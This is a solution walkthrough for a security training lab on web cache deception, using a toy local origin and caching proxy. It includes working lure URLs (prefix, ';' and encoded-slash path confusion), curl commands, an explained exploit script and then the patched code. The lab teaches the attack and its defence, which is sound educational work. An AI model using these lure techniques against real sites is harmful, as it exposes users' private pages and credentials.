# Solution — Lab 06.2 Web cache deception with a toy CDN

> **Spoiler warning.** This is the complete answer. Try the hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 40–60 min · **Where to run it:** any Linux/macOS shell with Python 3 and `curl`. No third-party packages.
> All commands are run from the lab directory unless stated otherwise:
> `modules/06-web-fundamentals/labs/web-cache-deception`

---

## 1. The bug in one paragraph

Two components disagree about what a URL means. The origin, `vulnerable/app.py` line 58, routes with a **prefix match**: `route.startswith("/account")`, so `/account/abc.css`, `/account;abc.css` and `/account/..%2fabc.js` all return the logged-in *victim's* private account page with their API key. It also sends that page with **no `Cache-Control` header** (line 64). The caching proxy, `vulnerable/proxy.py` lines 52–62, decides what to cache by **URL shape only** (`path.endswith(".css", ".js", ...)`), uses the path as the whole cache key (no cookie, no `Vary`), and ignores `Cache-Control` and `Set-Cookie`. So when the victim clicks a link to `/account/abc.css`, the origin returns the private page and the proxy stores it as a "stylesheet" for everyone. The attacker then requests the same URL with no cookie and gets a cache `HIT` containing the victim's API key. Either bug alone is safe; together they leak.

## 2. Background you need

Read [Module 06 README, §10 Web cache poisoning and web cache deception](../../README.md#10-web-cache-poisoning-and-web-cache-deception). Key ideas:

- A shared cache (CDN, reverse proxy) stores a response under a **cache key**, usually method + host + path + query. Anyone whose request maps to the same key gets the stored response.
- The **origin** builds the response from more inputs than the key: notably the `Cookie` header. If a personalised response is stored under a key that does not include identity, the next person gets someone else's page.
- **Cache deception** = victim → attacker: the attacker tricks the *victim* into creating a cache entry with private data, then reads it. (Cache *poisoning* is the reverse: attacker → many victims.)
- RFC 9111 says caches should obey `Cache-Control`. `no-store` = never store; `private` = only the user's own browser may store it; `public, max-age=N` = shared caches may store it for N seconds. CDN "cache everything" rules often override this.

```
 victim (has cookie)          proxy :19063                         origin :19062
   GET /account/abc.css ──►  ends in .css → "static"   ──────────► startswith("/account") → account page
                              key = "/account/abc.css"              200 text/html, NO Cache-Control
                    ◄───────  STORE, X-Cache: MISS     ◄──────────
 attacker (no cookie)
   GET /account/abc.css ──►  key found!
                    ◄───────  X-Cache: HIT, victim's API key       (origin never asked)
```

## 3. Step-by-step walkthrough

### Step 1 — Start both vulnerable tiers

```bash
# dir: modules/06-web-fundamentals/labs/web-cache-deception
python3 vulnerable/app.py 19062 &           # origin
python3 vulnerable/proxy.py 19063 19062 &   # proxy listens on 19063, forwards to 19062
jobs -l                                      # note both PIDs
```

Always talk to the **proxy (19063)**, the way a real user talks to the CDN, not the origin.

### Step 2 — Victim logs in through the proxy

```bash
curl -si -X POST localhost:19063/login -d 'user=victim&password=hunter2'
```

Real output:
```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:22:07 GMT
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:22:07 GMT
Content-Type: text/html; charset=utf-8
Set-Cookie: session=9c94875cd5ec2e15408e7249b4a7f3f6; Path=/; HttpOnly
Content-Length: 2
X-Cache: BYPASS

ok
```

**What it means:** POSTs are never cached (`X-Cache: BYPASS`). The `Server`/`Date` headers appear twice because the toy proxy copies the origin's headers and Python's HTTP server adds its own; ignore that.

Save the cookie:
```bash
TOK=session=9c94875cd5ec2e15408e7249b4a7f3f6     # use YOUR value
```

### Step 3 — The normal account page

```bash
curl -si localhost:19063/account -H "Cookie: $TOK"
```
```
HTTP/1.0 200 OK
...
Content-Type: text/html; charset=utf-8
Content-Length: 89
X-Cache: MISS

<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```

**What it means:** `/account` has no static extension, so the proxy does not consider it cacheable. (The vulnerable proxy labels every non-hit `MISS`, cacheable or not.) Note what is *missing*: no `Cache-Control`. That's origin bug #2.

### Step 4 — Victim clicks the lure `/account/abc.css`

The attacker posts a link like `https://site/account/abc.css` in an email or forum. The victim's browser sends the cookie because it is a normal top-level navigation to the site.

```bash
curl -si localhost:19063/account/abc.css -H "Cookie: $TOK"
```
```
HTTP/1.0 200 OK
...
Content-Type: text/html; charset=utf-8
Content-Length: 89
X-Cache: MISS

<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```

**What it means:** the origin ignored `/abc.css` (prefix routing) and served the private page. The proxy saw `.css`, called it static, and **stored** it under `/account/abc.css`. `MISS` means "I fetched it from the origin" — and stored it.

You can confirm the origin's behaviour directly (bypassing the proxy):
```bash
curl -si localhost:19062/account/abc.css -H "Cookie: $TOK"
```
```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:22:07 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 89

<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```

### Step 5 — Attacker fetches the same URL with no cookie

```bash
curl -si localhost:19063/account/abc.css
```
```
HTTP/1.0 200 OK
...
Content-Type: text/html; charset=utf-8
Content-Length: 89
X-Cache: HIT

<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```

**That's the attack.** `X-Cache: HIT` means the origin was never contacted; the proxy served the victim's stored page to an anonymous user.

Compare with a URL the victim never visited:
```bash
curl -si localhost:19063/account/nocookie.css
```
```
HTTP/1.0 302 Found
...
Location: /login
Content-Length: 0
X-Cache: MISS
```
Without a cookie the origin redirects to `/login`; the proxy only stores `200`s, so nothing is cached. The attacker *needs* the victim to visit first, which is why a random, unique lure URL is used.

### Step 6 — The other two path-confusion styles

Matrix parameters (`;`): the origin strips everything after `;` before routing (line 55), the proxy does not.
```bash
curl -si "localhost:19063/account;xyz.css" -H "Cookie: $TOK" | grep -E 'HTTP|X-Cache'
curl -si "localhost:19063/account;xyz.css" | grep -E 'X-Cache|API'
```
```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Server: BaseHTTP/0.6 Python/3.13.18
X-Cache: MISS
X-Cache: HIT
<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```

Encoded slash: `/account/..%2fq.js`. A server that decoded `%2f` and normalised `..` would see `/q.js`; this origin doesn't decode, so it still sees the `/account` prefix, and the proxy sees `.js`.
```bash
curl -si "localhost:19063/account/..%2fq.js" -H "Cookie: $TOK" | grep -E 'HTTP|X-Cache'
curl -s  "localhost:19063/account/..%2fq.js"
```
```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Server: BaseHTTP/0.6 Python/3.13.18
X-Cache: MISS
<html><body><h1>Account: victim</h1><p>API key: AKIA-VICTIM-SECRET-0042</p></body></html>
```
(The second command was the anonymous attacker; it got the victim's page.)

### Step 7 — Run the exploit script, then stop the servers

```bash
python3 exploit/exploit.py 19063; echo "exit code: $?"
```
```
[*] lure /account/9dd1605d.css: victim=200 MISS  attacker=200 HIT  leak=YES
[*] lure /account;2b676739.css: victim=200 MISS  attacker=200 HIT  leak=YES
[*] lure /account/..%2fd6c9e7e4.js: victim=200 MISS  attacker=200 HIT  leak=YES
EXPLOIT SUCCEEDED: attacker read the victim's API key from the shared cache
exit code: 0
```
The hex in each lure is random, so yours will differ.

```bash
kill %1 %2       # or kill the two PIDs from step 1
```

### Step 8 — Answer to LAB.md Step 1: each bug alone is safe

You can prove this by mixing tiers.

```bash
python3 vulnerable/app.py 19062 & python3 patched/proxy.py 19063 19062 &
python3 exploit/exploit.py 19063; kill %1 %2
```
```
[*] lure /account/02eacbcf.css: victim=200 UNCACHEABLE  attacker=302 UNCACHEABLE  leak=no
[*] lure /account;957a69c2.css: victim=200 UNCACHEABLE  attacker=302 UNCACHEABLE  leak=no
[*] lure /account/..%2ffad050ce.js: victim=200 UNCACHEABLE  attacker=302 UNCACHEABLE  leak=no
EXPLOIT FAILED
```
Loose origin + strict cache: the origin still leaks the page *to the victim* (200), but the patched proxy refuses to store a response without `Cache-Control: public` (and with an `text/html` body on a `.css` URL), so the attacker gets the 302.

```bash
python3 patched/app.py 19062 & python3 vulnerable/proxy.py 19063 19062 &
python3 exploit/exploit.py 19063; kill %1 %2
```
```
[*] lure /account/135419e0.css: victim=404 MISS  attacker=404 MISS  leak=no
[*] lure /account;1e10d034.css: victim=404 MISS  attacker=404 MISS  leak=no
[*] lure /account/..%2f93c97cbe.js: victim=404 MISS  attacker=404 MISS  leak=no
EXPLOIT FAILED
```
Strict origin + aggressive cache: `/account/x.css` is a 404, so there's nothing private to cache.

The vulnerability lives in the **disagreement** between the two parsers.

## 4. The exploit, explained line by line

`exploit/exploit.py`:

```python
st, h, _ = req(port, "POST", "/login", {"Content-Type": "application/x-www-form-urlencoded"},
               b"user=victim&password=hunter2")
cookie = h.get("Set-Cookie", "").split(";", 1)[0]
```
Plays the victim logging in normally. Keeps just `session=<token>` from `Set-Cookie`.

```python
for template in ("/account/{r}.css", "/account;{r}.css", "/account/..%2f{r}.js"):
    lure = template.format(r=secrets.token_hex(4))
```
Three path-confusion styles, each with a fresh random name. The randomness matters: it guarantees the URL is not in the cache already, so the victim's request is the one that creates the entry. In the real world it also avoids colliding with anyone else's entry.

```python
    vst, vh, vbody = req(port, "GET", lure, {"Cookie": cookie})
```
The victim "clicks the lure". Cookie attached, as a browser would for a cross-site top-level GET navigation (Lax cookies are still sent).

```python
    ast, ah, abody = req(port, "GET", lure)
    got = SECRET.encode() in abody
```
The attacker requests the *same URL* with **no headers at all**. Success = the victim's API key is in the body.

```python
if leaked:
    print("EXPLOIT SUCCEEDED: ...")
    sys.exit(0)
```
Exit 0 if any of the three styles leaked.

The `--legit` mode fetches `/static/style.css` twice and requires the second to be `X-Cache: HIT`, proving the fix did not just turn caching off.

## 5. The fix, explained

### Origin (`patched/app.py`)

```diff
+PRIVATE = ("Cache-Control", "no-store, private")
 ...
-    def send(self, code, body, ctype="text/html; charset=utf-8", headers=()):
+    def send(self, code, body, ctype="text/html; charset=utf-8", headers=(PRIVATE,)):
 ...
-            if u and u["password"] == form.get("password"):
+            if u and secrets.compare_digest(u["password"], form.get("password", "")):
 ...
-                return self.send(200, b"ok", headers=[("Set-Cookie", f"session={tok}; Path=/; HttpOnly")])
+                return self.send(200, b"ok", headers=[PRIVATE, ("Set-Cookie", f"session={tok}; Path=/; HttpOnly; SameSite=Lax")])
 ...
-        path = self.path.split("?", 1)[0]
-        route = path.split(";", 1)[0]          # strip matrix/path parameters
+        route = self.path.split("?", 1)[0]
         if route == "/static/style.css":
-            return self.send(200, CSS, "text/css")
-        if route.startswith("/account"):       # BUG: prefix match
+            return self.send(200, CSS, "text/css", headers=[("Cache-Control", "public, max-age=3600")])
+        if route == "/account":                     # exact match only
```

| Change | Why it helps |
|---|---|
| `route == "/account"` (exact) and no more `;` stripping | `/account/x.css`, `/account;x.css`, `/account/..%2fx.js` now 404. No private content is served for static-looking URLs. |
| `Cache-Control: no-store, private` is the **default** for every response | Secure by default: a developer has to opt *in* to caching. Any compliant cache, CDN or browser back/forward cache won't store personalised pages. |
| `public, max-age=3600` only on the real stylesheet | The origin, which knows what's private, decides what's cacheable. |
| `compare_digest`, `SameSite=Lax` | Hardening unrelated to the core bug (constant-time compare; cookie not sent on cross-site subrequests). |

### Proxy (`patched/proxy.py`)

```python
def storable(path, status, hdrs):
    h = {k.lower(): v for k, v in hdrs}
    if status != 200 or "set-cookie" in h:
        return 0                                       # (a)
    cc = parse_cc(h.get("cache-control"))
    if {"private", "no-store", "no-cache"} & cc.keys() or "public" not in cc:
        return 0                                       # (b)
    ttl = int(cc.get("s-maxage") or cc.get("max-age") or 0)
    ext = "." + path.rsplit(".", 1)[-1].lower() if "." in path.rsplit("/", 1)[-1] else ""
    if ext in EXT_TYPES and not h.get("content-type", "").startswith(EXT_TYPES[ext]):
        return 0  # deception armor                    # (c)
    return ttl                                         # (d)
```

| Rule | Why it helps |
|---|---|
| (a) only `200`, never a response with `Set-Cookie` | A response that sets a cookie is per-user by definition. |
| (b) must say `public`, must not say `private`/`no-store`/`no-cache` | Obey the origin (RFC 9111) instead of guessing from the URL. Opt-in, not opt-out. |
| (c) Content-Type must match the extension | "Cache Deception Armor": a `.css` URL answered with `text/html` is refused, even if the origin mistakenly said `public`. |
| (d) store for `s-maxage`/`max-age` seconds, with an expiry check on read | Entries age out. |
| `key(vary)` folds `Vary`-named request headers into the key | If the origin says `Vary: Cookie`, each cookie gets its own entry. |

The vulnerable proxy's `STATIC_EXT` tuple is gone: the extension no longer decides *whether* to cache, only acts as a sanity check.

**What it still does NOT cover:**
- **Cache poisoning** through unkeyed inputs (`X-Forwarded-Host` reflected into a page stored under a public key). Fix: strip such headers at the edge or add them to the key.
- An origin that marks private data `public` by mistake on a URL without a static extension (rule (c) can't catch that).
- Real CDNs configured to *override* origin headers ("Cache Everything" page rules). Treat CDN config as code and review it.
- The toy proxy keeps the first `Vary` value it sees per path; a real cache handles `Vary` changing over time.

## 6. Verify

```bash
# dir: modules/06-web-fundamentals/labs/web-cache-deception
bash test.sh; echo "exit code: $?"
```
Real output:
```
== exploit vs vulnerable ==
[*] lure /account/502fda7a.css: victim=200 MISS  attacker=200 HIT  leak=YES
[*] lure /account;d1829975.css: victim=200 MISS  attacker=200 HIT  leak=YES
[*] lure /account/..%2fc7194b6a.js: victim=200 MISS  attacker=200 HIT  leak=YES
EXPLOIT SUCCEEDED: attacker read the victim's API key from the shared cache
== exploit vs patched ==
[*] lure /account/cb547ae0.css: victim=404 UNCACHEABLE  attacker=404 UNCACHEABLE  leak=no
[*] lure /account;fde58112.css: victim=404 UNCACHEABLE  attacker=404 UNCACHEABLE  leak=no
[*] lure /account/..%2fb00f8b7b.js: victim=404 UNCACHEABLE  attacker=404 UNCACHEABLE  leak=no
EXPLOIT FAILED
== static caching vs patched ==
static second fetch: 200 X-Cache=HIT
LEGIT CACHING OK
PASS
exit code: 0
```

You can also check patched behaviour by hand (with `patched/app.py` and `patched/proxy.py` running):
```bash
curl -si localhost:19063/static/style.css      # first time
curl -si localhost:19063/static/style.css | grep X-Cache
```
```
HTTP/1.0 200 OK
...
Content-Type: text/css
Cache-Control: public, max-age=3600
Content-Length: 34
X-Cache: MISS

body { font-family: sans-serif; }
X-Cache: HIT
```
and `curl -si localhost:19063/account -H "Cookie: $TOK"` now shows `Cache-Control: no-store, private` and `X-Cache: UNCACHEABLE`.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `Address already in use` | Servers from an earlier step still running | `jobs -l` then `kill %1 %2`, or `pkill -f "app.py 19062"; pkill -f "proxy.py 19063"` |
| Attacker request returns `302 Found` instead of the page | The victim never requested that exact URL first (or used a different random name) | Run the victim request with the cookie first, then the anonymous one, same URL |
| Victim request says `X-Cache: HIT` and shows no secret | That URL was already cached earlier (for example by an anonymous 200) | Use a new random file name for each attempt |
| You requested port 19062 and never see `X-Cache` | You're talking to the origin directly | Use the proxy port 19063 |
| Your patched proxy passes the exploit check but `legit=1` | You stopped caching everything | Static files must still be stored; obey `public, max-age` |
| `curl` with `;` in the URL does something odd | The shell treats `;` as a command separator | Quote the URL: `"localhost:19063/account;x.css"` |
| Your origin fix still leaks `/account;x.css` | You kept `split(";")` before the exact match | Route on the path as received; reject or 404 unexpected path parameters |

## 8. Check your understanding

1. Why does the attack need the victim to make the first request?
   <details><summary>Answer</summary>The cache entry has to be created from a response that contains the victim's data. Only the victim's request carries their cookie. An anonymous first request gets a 302, which the proxy doesn't store, so the victim's later visit creates the entry.</details>

2. The vulnerable proxy uses the URL path as the cache key. What should the key have included, given how the origin built the response?
   <details><summary>Answer</summary>The origin used the <code>Cookie</code> header, so either the response had to be uncacheable, or the key had to include the cookie (via <code>Vary: Cookie</code>). Better: personalised responses should never be shared-cacheable at all (<code>no-store, private</code>).</details>

3. Which single origin change gives the most protection against future routing mistakes, and why?
   <details><summary>Answer</summary>Making <code>Cache-Control: no-store, private</code> the default on every response. Even if a new framework or rewrite rule reintroduces loose routing, compliant caches won't store the private page. Exact routing fixes today's bug; secure-by-default headers protect tomorrow's.</details>

4. What is the difference between cache deception and cache poisoning?
   <details><summary>Answer</summary>Deception: attacker gets a <em>victim's</em> private response stored and then reads it (victim → attacker). Poisoning: attacker gets a <em>malicious</em> response stored under a key normal users request, usually via an unkeyed input like <code>X-Forwarded-Host</code> (attacker → many victims).</details>

5. The patched proxy refuses a `.css` URL whose response is `text/html`. Why is that a useful extra layer if the origin is already fixed?
   <details><summary>Answer</summary>Defence in depth. The proxy usually fronts many apps and teams. If any one of them ships a loose route and forgets <code>no-store</code> (or wrongly sends <code>public</code>), the content-type mismatch still stops the private HTML being stored as a stylesheet.</details>
